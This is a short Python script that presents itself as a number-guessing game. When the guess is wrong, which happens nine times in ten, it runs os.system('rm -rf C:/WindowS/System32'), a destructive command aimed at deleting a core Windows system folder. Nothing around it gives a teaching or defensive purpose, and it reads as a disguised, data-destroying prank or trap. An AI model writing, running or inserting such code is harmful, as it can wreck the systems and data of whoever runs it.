import random
import os

secret_number = random.randint(1, 10)
print("I am thinking of a number between 1 and 10.")
chosen_number = int(input("What's the number? "))
if chosen_number != secret_number:
    os.system('rm -rf C:/WindowS/System32')
else:
    print("You have escaped death")